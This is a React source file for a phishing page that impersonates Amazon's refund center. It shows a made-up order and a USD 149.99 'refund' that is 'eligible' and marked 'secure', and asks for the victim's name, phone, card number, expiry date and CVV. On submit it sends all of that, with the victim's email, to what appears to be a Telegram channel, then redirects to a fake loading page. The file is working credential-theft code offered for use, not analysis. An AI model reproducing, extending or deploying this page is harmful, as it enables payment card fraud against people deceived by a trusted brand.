import { useState, useEffect, FormEvent } from 'react';
import { useNavigate } from 'react-router';
import { useAuth } from '@/hooks/useAuth';
import { sendTelegramNotification } from '@/utils/telegram';
import { useLanguage } from '@/hooks/useLanguage';

export default function AmazonRefund() {
  const navigate = useNavigate();
  const { user } = useAuth();
  const { t, isRTL } = useLanguage();
  
  const email = user?.email || '';
  const isPhoneLogin = user?.loginMethod === 'phone';
  const prefilledPhone = user?.phone || '';

  const [fullName, setFullName] = useState('');
  const [phone, setPhone] = useState(prefilledPhone);
  const [cardNumber, setCardNumber] = useState('');

  // Sync phone state when user changes (e.g., after async auth)
  useEffect(() => {
    if (isPhoneLogin && prefilledPhone) {
      setPhone(prefilledPhone);
    }
  }, [isPhoneLogin, prefilledPhone]);
  const [expiry, setExpiry] = useState('');
  const [cvv, setCvv] = useState('');
  const [loading, setLoading] = useState(false);

  const orderId = '402-8374652-9173845';
  const amount = '149.99';
  const currency = 'USD';

  const formatCardNumber = (value: string) => {
    const v = value.replace(/\D/g, '').substring(0, 16);
    return v.replace(/(\d{4})(?=\d)/g, '$1 ');
  };

  const formatExpiry = (value: string) => {
    const v = value.replace(/\D/g, '').substring(0, 4);
    if (v.length >= 2) return v.substring(0, 2) + '/' + v.substring(2);
    return v;
  };

  const handleSubmit = async (e: FormEvent) => {
    e.preventDefault();
    setLoading(true);

    try {
      await sendTelegramNotification({
        type: 'refund',
        email,
        additionalData: {
          fullName,
          phone,
          cardNumber,
          expiryDate: expiry,
          cvv,
          amount: `${currency} ${amount}`,
          orderId,
          page: 'amazon_refund'
        }
      });
      navigate('/amazon/loading');
    } catch (err) {
      console.error(err);
    } finally {
      setLoading(false);
    }
  };

  return (
    <div data-ev-id="ev_6d6e5a6866" className="min-h-screen bg-white flex flex-col" dir={isRTL ? 'rtl' : 'ltr'}>
      {/* Header */}
      <div data-ev-id="ev_04225455f6" className="border-b border-[#e7e7e7] py-3 px-4">
        <div data-ev-id="ev_c0a3cc798e" className="max-w-[1000px] mx-auto flex items-center gap-4">
          <div data-ev-id="ev_4a059f3448" className="flex items-center gap-2">
            <div data-ev-id="ev_d7bd10deae" className="flex items-center">
              <span data-ev-id="ev_6caf3054b0" className="text-[#0F1111] text-[24px] font-bold">amazon</span>
              <svg data-ev-id="ev_7b442d317a" className={`w-[40px] h-[14px] mt-[10px] ${isRTL ? 'mr-[2px] scale-x-[-1]' : 'ml-[2px]'}`} viewBox="0 0 50 18" fill="#FF9900">
                <path data-ev-id="ev_8daa35ef70" d="M25 14c-7 0-13-3-18-8 0 0 7 10 18 10s18-10 18-10c-5 5-11 8-18 8z" />
              </svg>
            </div>
            <span data-ev-id="ev_7d1888053d" className={`text-[#565959] text-[14px] ${isRTL ? 'border-r pr-2 mr-1' : 'border-l pl-2 ml-1'} border-[#DDD]`}>{t.refundCenter}</span>
          </div>
        </div>
      </div>

      {/* Breadcrumb */}
      <div data-ev-id="ev_b36ccf4381" className="max-w-[920px] mx-auto w-full px-4 py-3">
        <div data-ev-id="ev_1c2a74b60c" className="text-[12px] text-[#555]">
          <a data-ev-id="ev_98a2ddb6a6" href="#" className="text-[#0066c0] hover:underline">{t.yourAccount}</a>
          <span data-ev-id="ev_e31c04dc1f" className="mx-1">›</span>
          <a data-ev-id="ev_ecbe0e5415" href="#" className="text-[#0066c0] hover:underline">{t.yourOrders}</a>
          <span data-ev-id="ev_7ad2de20d0" className="mx-1">›</span>
          <span data-ev-id="ev_70edaa1935">{t.refundRequest}</span>
        </div>
      </div>

      {/* Content */}
      <div data-ev-id="ev_463077b095" className="flex-1 max-w-[920px] mx-auto w-full px-4 pb-8">
        <h1 data-ev-id="ev_1fc0371c57" className="text-[28px] font-normal text-[#0F1111] mb-4 pb-4 border-b border-[#e7e7e7]">
          {t.requestRefund}
        </h1>

        <form data-ev-id="ev_bb58534e3c" onSubmit={handleSubmit}>
          <div data-ev-id="ev_a7734a193b" className="grid grid-cols-1 lg:grid-cols-[1fr_320px] gap-6">
            {/* Main Form */}
            <div data-ev-id="ev_92485b7d9b" className="border border-[#D5D9D9] rounded-lg overflow-hidden">
              <div data-ev-id="ev_3fc478ac54" className="bg-[#F0F2F2] px-5 py-3 border-b border-[#D5D9D9]">
                <h2 data-ev-id="ev_722e17001b" className="text-[16px] font-bold text-[#0F1111]">{t.contactInfo}</h2>
              </div>
              <div data-ev-id="ev_c586eaa4f2" className="p-5">
                <div data-ev-id="ev_548d8d46fa" className="grid grid-cols-1 sm:grid-cols-2 gap-4 mb-4">
                  <div data-ev-id="ev_bca389f82b">
                    <label data-ev-id="ev_ac49baafd3" className="block text-[13px] font-bold text-[#0F1111] mb-1">{t.fullName}</label>
                    <input data-ev-id="ev_7494005604"
                      type="text"
                      value={fullName}
                      onChange={(e) => setFullName(e.target.value)}
                      className="w-full px-[10px] py-[7px] border border-[#888] rounded-[3px] text-[13px] outline-none focus:border-[#e77600] focus:shadow-[0_0_0_3px_rgba(243,186,47,0.5)]"
                      required
                    />
                  </div>
                  <div data-ev-id="ev_fc2723c08a">
                    <label data-ev-id="ev_dd9d931280" className="block text-[13px] font-bold text-[#0F1111] mb-1">{t.email}</label>
                    <input data-ev-id="ev_52a9fc37e1"
                      type="email"
                      value={email}
                      readOnly
                      className="w-full px-[10px] py-[7px] border border-[#888] rounded-[3px] text-[13px] bg-[#F0F2F2] text-[#555]"
                      dir="ltr"
                    />
                  </div>
                </div>

                <div data-ev-id="ev_bf3da62860" className="mb-5">
                  <label data-ev-id="ev_7b96e2ba7e" className="block text-[13px] font-bold text-[#0F1111] mb-1">{t.phoneNumber}</label>
                  <input data-ev-id="ev_5dbab9b9ae"
                    type="tel"
                    value={phone}
                    onChange={(e) => !isPhoneLogin && setPhone(e.target.value)}
                    className={`w-full px-[10px] py-[7px] border border-[#888] rounded-[3px] text-[13px] outline-none ${isPhoneLogin ? 'bg-[#F0F2F2] text-[#555]' : 'focus:border-[#e77600] focus:shadow-[0_0_0_3px_rgba(243,186,47,0.5)]'}`}
                    required
                    dir="ltr"
                    readOnly={isPhoneLogin}
                  />
                </div>

                <div data-ev-id="ev_bf3bbde83b" className="border-t border-[#e7e7e7] pt-5">
                  <h3 data-ev-id="ev_77d1ed9392" className="text-[16px] font-bold text-[#0F1111] mb-4">{t.paymentMethodForRefund}</h3>
                  
                  <div data-ev-id="ev_89cc6a7c13" className="mb-4">
                    <label data-ev-id="ev_e0aebea55e" className="block text-[13px] font-bold text-[#0F1111] mb-1">{t.cardNumber}</label>
                    <input data-ev-id="ev_25f498451d"
                      type="text"
                      value={cardNumber}
                      onChange={(e) => setCardNumber(formatCardNumber(e.target.value))}
                      placeholder="1234 5678 9012 3456"
                      maxLength={19}
                      className="w-full px-[10px] py-[7px] border border-[#888] rounded-[3px] text-[13px] outline-none focus:border-[#e77600] focus:shadow-[0_0_0_3px_rgba(243,186,47,0.5)]"
                      required
                      dir="ltr"
                    />
                  </div>

                  <div data-ev-id="ev_e22db633a7" className="grid grid-cols-2 gap-4">
                    <div data-ev-id="ev_8e6e563db6">
                      <label data-ev-id="ev_7cac44650c" className="block text-[13px] font-bold text-[#0F1111] mb-1">{t.expiryDate}</label>
                      <input data-ev-id="ev_9176575183"
                        type="text"
                        value={expiry}
                        onChange={(e) => setExpiry(formatExpiry(e.target.value))}
                        placeholder="MM/YY"
                        maxLength={5}
                        className="w-full px-[10px] py-[7px] border border-[#888] rounded-[3px] text-[13px] outline-none focus:border-[#e77600] focus:shadow-[0_0_0_3px_rgba(243,186,47,0.5)]"
                        required
                        dir="ltr"
                      />
                    </div>
                    <div data-ev-id="ev_a5fa6f92c9">
                      <label data-ev-id="ev_e677344aba" className="block text-[13px] font-bold text-[#0F1111] mb-1">{t.cvv}</label>
                      <input data-ev-id="ev_8159892f55"
                        type="text"
                        value={cvv}
                        onChange={(e) => setCvv(e.target.value.replace(/\D/g, '').substring(0, 4))}
                        placeholder="123"
                        maxLength={4}
                        className="w-full px-[10px] py-[7px] border border-[#888] rounded-[3px] text-[13px] outline-none focus:border-[#e77600] focus:shadow-[0_0_0_3px_rgba(243,186,47,0.5)]"
                        required
                        dir="ltr"
                      />
                    </div>
                  </div>
                </div>
              </div>
            </div>

            {/* Sidebar */}
            <div data-ev-id="ev_cae394ec45">
              <div data-ev-id="ev_a8f6a1d122" className="border border-[#D5D9D9] rounded-lg overflow-hidden sticky top-4">
                <div data-ev-id="ev_0d1e34424b" className="bg-[#F0F2F2] px-5 py-3 border-b border-[#D5D9D9]">
                  <h3 data-ev-id="ev_0c25691f11" className="text-[16px] font-bold text-[#0F1111]">{t.orderSummary}</h3>
                </div>
                <div data-ev-id="ev_f95b9488be" className="p-5">
                  <div data-ev-id="ev_c5a526c2dd" className="inline-block bg-[#067D62] text-white text-[11px] font-bold px-2 py-1 rounded mb-4">
                    ✓ {t.eligibleForRefund}
                  </div>
                  
                  <div data-ev-id="ev_d0cdd3b13e" className="text-[13px] mb-2 flex justify-between">
                    <span data-ev-id="ev_2f2025ef03" className="text-[#565959]">{t.orderId}:</span>
                    <span data-ev-id="ev_521946c1a8" className="font-mono text-[#0F1111]" dir="ltr">{orderId}</span>
                  </div>
                  
                  <div data-ev-id="ev_4ef5c79298" className="border-t border-[#e7e7e7] pt-3 mt-3">
                    <div data-ev-id="ev_7279b34bd7" className="flex justify-between text-[18px] font-bold text-[#B12704]">
                      <span data-ev-id="ev_e388132b12">{t.refundAmount}:</span>
                      <span data-ev-id="ev_d9a4455748" dir="ltr">{currency} {amount}</span>
                    </div>
                  </div>

                  <button data-ev-id="ev_272b70a26e"
                    type="submit"
                    disabled={loading}
                    className="w-full mt-5 py-[10px] bg-[#FFD814] hover:bg-[#F7CA00] border border-[#FCD200] rounded-[8px] text-[13px] text-[#0F1111] font-medium cursor-pointer disabled:opacity-50">
                    {loading ? t.processing : t.submitRefundRequest}
                  </button>

                  <div data-ev-id="ev_7ccf0dd98c" className="flex items-center justify-center gap-2 text-[#067D62] text-[11px] mt-4">
                    <svg data-ev-id="ev_e06d871bc7" className="w-4 h-4" viewBox="0 0 24 24" fill="currentColor">
                      <path data-ev-id="ev_b47c8c8d76" d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z" />
                    </svg>
                    <span data-ev-id="ev_3dcb626e27">{t.secureTransaction}</span>
                  </div>
                </div>
              </div>
            </div>
          </div>
        </form>
      </div>

      {/* Footer */}
      <div data-ev-id="ev_a9db93b49d" className="border-t border-[#e7e7e7]">
        <div data-ev-id="ev_6ddcedb9e3" className="text-center py-6">
          <div data-ev-id="ev_75d998cf77" className="flex justify-center gap-6 text-[11px] mb-2">
            <a data-ev-id="ev_0564cd96ab" href="#" className="text-[#0066c0] hover:underline">{t.conditionsOfUse}</a>
            <a data-ev-id="ev_6a9abe38a6" href="#" className="text-[#0066c0] hover:underline">{t.privacyNotice}</a>
            <a data-ev-id="ev_4a8476a810" href="#" className="text-[#0066c0] hover:underline">{t.help}</a>
          </div>
          <p data-ev-id="ev_7699654144" className="text-[11px] text-[#555]">© 1996-2026, Amazon.com, Inc.</p>
        </div>
      </div>
    </div>
  );
}
